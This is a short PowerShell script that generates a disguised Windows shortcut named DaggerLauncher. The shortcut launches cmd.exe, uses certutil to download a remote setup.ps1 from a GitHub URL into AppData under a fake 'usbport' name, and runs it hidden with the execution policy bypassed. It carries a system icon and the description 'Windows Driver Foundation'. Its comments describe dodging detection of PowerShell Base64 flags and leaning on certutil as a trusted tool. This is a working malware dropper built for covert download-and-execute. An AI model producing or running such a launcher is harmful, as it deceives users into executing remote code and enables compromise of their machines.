# ==========================================
# CONFIGURATION
# ==========================================
$Ps1Url = "https://raw.githubusercontent.com/thomas39521/dagger/main/setup.ps1" 
$RandomHex = ([System.Guid]::NewGuid().ToString().Substring(0,4)).ToUpper()

# ==========================================
# Build the Shortcut
# ==========================================
$ShortcutPath = "D:\JongUiSong Data\dagger\DaggerLauncher.lnk" 
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($ShortcutPath)

# Point to cmd.exe to avoid PowerShell Base64 flags
$Shortcut.TargetPath = "C:\Windows\System32\cmd.exe"
# Uses certutil (trusted by Windows) to download the PS1, then runs it hidden
$Shortcut.Arguments = "/c certutil.exe -urlcache -split -f `"$Ps1Url`" `"%APPDATA%\usbport_$RandomHex.ps1`" && powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"%APPDATA%\usbport_$RandomHex.ps1`" -RunId $RandomHex"
$Shortcut.WorkingDirectory = "D:\JongUiSong Data\dagger"
$Shortcut.IconLocation = "C:\Windows\System32\shell32.dll,21" 
$Shortcut.Description = "Windows Driver Foundation"
$Shortcut.WindowStyle = 7 # Minimized

$Shortcut.Save()
Write-Host "Shortcut generated successfully at: $ShortcutPath" -ForegroundColor Green